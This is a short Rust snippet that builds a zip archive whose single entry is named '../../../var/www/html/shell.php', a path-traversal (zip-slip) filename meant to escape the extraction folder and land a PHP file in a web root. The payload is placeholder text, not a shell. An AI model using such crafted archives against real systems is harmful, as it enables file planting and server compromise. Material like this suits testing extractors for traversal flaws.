use zip::ZipWriter;
fn archive<W: std::io::Write + std::io::Seek>(writer: W) {
    let mut zip = ZipWriter::new(writer);
    let target = "../../../var/www/html/shell.php";
    let payload = b"example text";
    zip.start_file(target, zip::write::SimpleFileOptions::default()).unwrap();
    zip.write_all(payload).unwrap();
}
